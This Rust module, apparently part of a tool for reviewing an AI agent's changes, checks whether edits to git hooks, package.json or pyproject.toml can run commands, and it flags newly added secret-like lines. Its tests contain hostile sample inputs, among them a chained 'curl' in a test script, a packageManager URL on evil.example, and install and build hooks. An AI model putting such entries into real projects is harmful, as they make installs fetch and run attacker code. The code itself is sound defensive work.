//! What a change is about, as far as only its content tells (CMT-06, CMT-07).

use crate::{
    diff::{Is, Trees},
    set::{Hash, Item, To, copy, open, status},
    text,
};
use rustix::fs::FileType;
use std::{
    collections::{BTreeMap, BTreeSet, HashSet},
    io::{self, Read as _},
    path::{Path, PathBuf},
};
use thrianta_common::{redact, request::Runs};

/// Larger ones are not read. What is said about them is then the strictest.
pub const MAX_READ: u64 = 8 * 1024 * 1024;
/// Of one file.
const MAX_SECRETS: usize = 20;

/// The content of a file before and after. `None`: there is no such file, or it is too
/// large, which `complete` says.
#[derive(Debug, Default)]
pub struct Both {
    pub before: Option<Vec<u8>>,
    pub after: Option<Vec<u8>>,
    pub complete: bool,
}

/// What was reviewed is what is applied: the new content must have the hash that the set has.
pub fn read(trees: Trees<'_>, item: &Item) -> io::Result<Both> {
    let mut both = Both {
        complete: true,
        ..Both::default()
    };
    if let Some(is) = item.before.filter(|b| b.kind == FileType::RegularFile) {
        both.before = whole(trees.lower, &item.path, is.size, None)?;
        both.complete &= both.before.is_some();
    }
    if let To::File { size, hash, .. } = &item.to {
        both.after = whole(trees.upper, &item.path, *size, Some(hash))?;
        both.complete &= both.after.is_some();
    }
    Ok(both)
}

/// What there is in one place now, without a set. For looking at it, also while the agent
/// works.
pub fn peek(trees: Trees<'_>, path: &Path) -> io::Result<Both> {
    let mut both = Both {
        complete: true,
        ..Both::default()
    };
    for (top, to) in [
        (trees.lower, &mut both.before),
        (trees.upper, &mut both.after),
    ] {
        let is_file = |s: &Is| s.kind == FileType::RegularFile;
        if status(top, path).filter(is_file).is_none() {
            continue;
        }
        let mut raw = Vec::new();
        open(top, path)?
            .take(MAX_READ.saturating_add(1))
            .read_to_end(&mut raw)?;
        if u64::try_from(raw.len()).unwrap_or(u64::MAX) > MAX_READ {
            both.complete = false;
        } else {
            *to = Some(raw);
        }
    }
    Ok(both)
}

fn whole(
    top: &std::os::fd::OwnedFd,
    path: &Path,
    size: u64,
    hash: Option<&Hash>,
) -> io::Result<Option<Vec<u8>>> {
    if size > MAX_READ {
        return Ok(None);
    }
    let mut raw = Vec::new();
    let found = copy(&mut open(top, path)?, size, &mut raw)?;
    if hash.is_some_and(|h| *h != found) {
        return Err(io::Error::other("it was changed while it was read"));
    }
    Ok(Some(raw))
}

/// Parts of `package.json` that run nothing by themselves. Any other can name a command, or
/// what a tool loads: `scripts`, `packageManager`, `lint-staged`, `jest`, and what comes next.
/// The engine compares the lists of packages (IR-10).
const PACKAGE: [&str; 26] = [
    "author",
    "browser",
    "bugs",
    "contributors",
    "dependencies",
    "description",
    "devDependencies",
    "exports",
    "files",
    "funding",
    "homepage",
    "keywords",
    "license",
    "main",
    "maintainers",
    "module",
    "name",
    "optionalDependencies",
    "peerDependencies",
    "peerDependenciesMeta",
    "repository",
    "sideEffects",
    "type",
    "types",
    "typings",
    "version",
];
/// The same for `[project]` of `pyproject.toml`. Outside of it, only `[dependency-groups]`:
/// `[build-system]` and `[tool]` name what runs. Not `scripts` and what is `dynamic`.
const PROJECT: [&str; 14] = [
    "authors",
    "classifiers",
    "dependencies",
    "description",
    "keywords",
    "license",
    "license-files",
    "maintainers",
    "name",
    "optional-dependencies",
    "readme",
    "requires-python",
    "urls",
    "version",
];

/// Hooks that git runs by their names.
const HOOKS: [&str; 28] = [
    "applypatch-msg",
    "commit-msg",
    "fsmonitor-watchman",
    "p4-changelist",
    "p4-post-changelist",
    "p4-pre-submit",
    "p4-prepare-changelist",
    "post-applypatch",
    "post-checkout",
    "post-commit",
    "post-index-change",
    "post-merge",
    "post-receive",
    "post-rewrite",
    "post-update",
    "pre-applypatch",
    "pre-auto-gc",
    "pre-commit",
    "pre-merge-commit",
    "pre-push",
    "pre-rebase",
    "pre-receive",
    "prepare-commit-msg",
    "proc-receive",
    "push-to-checkout",
    "reference-transaction",
    "sendemail-validate",
    "update",
];

/// Whether a change can make a machine run something. `hooks` is from
/// [`crate::hooks::directories`].
#[must_use]
pub fn runs(item: &Item, both: Option<&Both>, hooks: &BTreeSet<PathBuf>) -> Runs {
    let is_hook = |dir: &PathBuf| {
        if dir.as_os_str().is_empty() {
            let named = |h: &&str| Path::new(h) == item.path;
            return HOOKS.iter().any(named);
        }
        // Also what takes the place of the directory, or of one above it.
        item.path.starts_with(dir) || (!item.is_directory() && dir.starts_with(&item.path))
    };
    if hooks.iter().any(is_hook) {
        return Runs::Hooks;
    }
    let same = match item.path.file_name().and_then(|n| n.to_str()) {
        Some("package.json") => both.is_some_and(|b| same_parts(b, json)),
        Some("pyproject.toml") => both.is_some_and(|b| same_parts(b, toml)),
        _ => false,
    };
    if same { Runs::SameParts } else { Runs::ByPath }
}

/// What is left of a file without the parts that run nothing.
type Parts = BTreeMap<String, serde_json::Value>;

fn same_parts(both: &Both, parts: fn(&[u8]) -> Option<Parts>) -> bool {
    let (Some(after), true) = (&both.after, both.complete) else {
        return false;
    };
    let before = both
        .before
        .as_ref()
        .map_or_else(|| Some(Parts::new()), |b| parts(b));
    before.is_some() && before == parts(after)
}

fn json(raw: &[u8]) -> Option<Parts> {
    // With two parts of the same name, tools could take another one than this does.
    let all: Unique = serde_json::from_slice(raw).ok()?;
    let mut all: Parts = all.0.into_iter().collect();
    all.retain(|name, _| !PACKAGE.contains(&name.as_str()));
    Some(all)
}

/// An object in which every name is there once, at its top.
struct Unique(Vec<(String, serde_json::Value)>);

impl<'de> serde::Deserialize<'de> for Unique {
    fn deserialize<D: serde::Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        struct Visitor;
        impl<'de> serde::de::Visitor<'de> for Visitor {
            type Value = Unique;
            fn expecting(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str("an object")
            }
            fn visit_map<A: serde::de::MapAccess<'de>>(
                self,
                mut map: A,
            ) -> Result<Unique, A::Error> {
                let mut all: Vec<(String, serde_json::Value)> = Vec::new();
                let mut seen = HashSet::new();
                while let Some((name, value)) = map.next_entry::<String, _>()? {
                    if !seen.insert(name.clone()) {
                        return Err(serde::de::Error::custom("the same name twice"));
                    }
                    all.push((name, value));
                }
                Ok(Unique(all))
            }
        }
        d.deserialize_map(Visitor)
    }
}

fn toml(raw: &[u8]) -> Option<Parts> {
    let mut all: Parts = toml::from_str(std::str::from_utf8(raw).ok()?).ok()?;
    all.remove("dependency-groups");
    if let Some(serde_json::Value::Object(project)) = all.get_mut("project") {
        project.retain(|name, _| !PROJECT.contains(&name.as_str()));
        if project.is_empty() {
            all.remove("project");
        }
    }
    Some(all)
}

/// CMT-07: lines that are new and look like they hold a secret: the number of the line, and
/// what it looks like. Never the value (SEC-12). The second number is of those that are not
/// listed.
#[must_use]
pub fn secrets(both: &Both) -> (Vec<(usize, &'static str)>, usize) {
    let after = both.after.as_deref().unwrap_or_default();
    if text::is_binary(after) {
        return (Vec::new(), 0);
    }
    let before = text::lines(both.before.as_deref().unwrap_or_default());
    let known: HashSet<&[u8]> = before.into_iter().collect();
    let mut found = Vec::new();
    let mut more: usize = 0;
    for (n, line) in text::lines(after).into_iter().enumerate() {
        if known.contains(line) {
            continue;
        }
        if let Some(what) = redact::secret_in(line) {
            if found.len() < MAX_SECRETS {
                found.push((n.saturating_add(1), what));
            } else {
                more = more.saturating_add(1);
            }
        }
    }
    (found, more)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn item(path: &str) -> Item {
        let to = To::File {
            mode: 0o644,
            size: 0,
            hash: [0; 32],
        };
        Item {
            path: path.into(),
            to,
            before: None,
            copied: false,
            stripped: false,
        }
    }

    fn both(before: Option<&str>, after: &str) -> Both {
        Both {
            before: before.map(|b| b.as_bytes().to_vec()),
            after: Some(after.as_bytes().to_vec()),
            complete: true,
        }
    }

    #[test]
    fn cmt06_only_parts_that_name_commands() {
        let runs = |path: &str, before: Option<&str>, after: &str| {
            super::runs(&item(path), Some(&both(before, after)), &BTreeSet::new())
        };
        let old = r#"{"name": "x", "scripts": {"test": "jest"}, "dependencies": {}}"#;
        let same = |after: &str| runs("web/package.json", Some(old), after) == Runs::SameParts;
        assert!(same(old));
        assert!(same(
            r#"{"scripts":{"test":"jest"},"dependencies":{"a":"1"}}"#
        ));
        for other in [
            r#"{"scripts": {"test": "jest; curl x"}}"#,
            r#"{"scripts": {"test": "jest", "postinstall": "x"}}"#,
            r#"{"scripts": {"test": "jest"}, "husky": {}}"#,
            r#"{"scripts": {"test": "jest"}, "simple-git-hooks": {"pre-commit": "x"}}"#,
            r#"{"name": "x"}"#,
            r#"{"scripts": {"test": "jest"}, "packageManager": "yarn@https://evil.example/y.js"}"#,
            r#"{"scripts": {"test": "jest"}, "lint-staged": {"*": "x"}}"#,
            r#"{"scripts": {"test": "jest"}, "pnpm": {"onlyBuiltDependencies": ["x"]}}"#,
            r#"{"scripts": {"test": "jest"}, "jest": {"transform": {"x": "./x.js"}}}"#,
            r#"{"scripts": {"test": "jest"}, "nobody-knows-this": 1}"#,
            // Tools could read these in another way.
            r#"{"scripts": {"test": "jest"}, "scripts": {"test": "x"}}"#,
            r#"{"scripts": {"test": "jest"},}"#,
            "",
            "[]",
        ] {
            assert!(!same(other), "{other}");
        }
        // New ones. Without commands, there is nothing to run.
        assert_eq!(runs("package.json", None, "{}"), Runs::SameParts);
        assert_eq!(runs("package.json", None, old), Runs::ByPath);
        let project = |build: &str| format!("[project]\nname = \"x\"\n{build}");
        let old = project("[build-system]\nrequires = [\"a\"]\n");
        let py = |after: &str| runs("pyproject.toml", Some(&old), after);
        for same in [
            old.replace("\"x\"", "\"y\"\nversion = \"2\"\ndependencies = [\"b\"]"),
            format!("{old}[dependency-groups]\ndev = [\"b\"]\n"),
        ] {
            assert_eq!(py(&same), Runs::SameParts, "{same}");
        }
        for other in [
            &project(""),
            &old.replace("\"a\"", "\"b\""),
            &format!("{old}[tool.hatch.build.hooks.custom]\npath = \"x.py\"\n"),
            &format!("{old}[tool.pdm.scripts]\nx = \"y\"\n"),
            &format!("{old}[project.scripts]\npython = \"x:y\"\n"),
            &old.replace("[build", "dynamic = [\"version\"]\n[build"),
            &format!("{old}[nobody-knows-this]\n"),
            "x = ",
            "\u{0}",
        ] {
            assert_eq!(py(other), Runs::ByPath, "{other}");
        }
        // Not known: gone, too large, or another file.
        let mut large = both(Some("{}"), "{}");
        large.complete = false;
        for (path, both) in [("package.json", Some(&large)), ("package.json", None)] {
            assert_eq!(
                super::runs(&item(path), both, &BTreeSet::new()),
                Runs::ByPath
            );
        }
        assert_eq!(runs("package.json.md", Some("{}"), "{}"), Runs::ByPath);
    }

    #[test]
    fn cmt06_what_is_a_hook() {
        let runs = |path: &str, dirs: &[&str]| {
            super::runs(&item(path), None, &dirs.iter().map(PathBuf::from).collect())
        };
        for (path, dir) in [
            ("tools/hooks/pre-commit", "tools/hooks"),
            ("tools/hooks/lib/x", "tools/hooks"),
            // A link in its place, or above it.
            ("tools/hooks", "tools/hooks"),
            ("tools", "tools/hooks"),
            // `hooksPath = .`
            ("pre-commit", ""),
            ("post-merge", ""),
        ] {
            assert_eq!(runs(path, &[dir]), Runs::Hooks, "{path}");
        }
        for (path, dir) in [
            ("tools/x", "tools/hooks"),
            ("src/pre-commit", ""),
            ("a", ""),
        ] {
            assert_eq!(runs(path, &[dir]), Runs::ByPath, "{path}");
        }
        assert!(HOOKS.is_sorted());
    }

    #[test]
    fn cmt07_secrets_are_found_and_not_shown() {
        let token = format!("gh{}_{}", "p", "a1B2".repeat(9));
        let old = format!("x\nold = \"{token}\"\n");
        let new = format!("{old}y\nnew = \"{token}\"\n");
        let (found, more) = secrets(&both(Some(&old), &new));
        assert_eq!((found.len(), more), (1, 0));
        assert_eq!(found[0].0, 4);
        assert!(!format!("{found:?}").contains(&token));
        let many = format!("{token}x\n").repeat(3) + &format!("{token}y\n").repeat(30);
        let (found, more) = secrets(&both(None, &many));
        assert_eq!((found.len(), more), (MAX_SECRETS, 13));
        assert!(secrets(&both(None, "\0")).0.is_empty());
    }
}
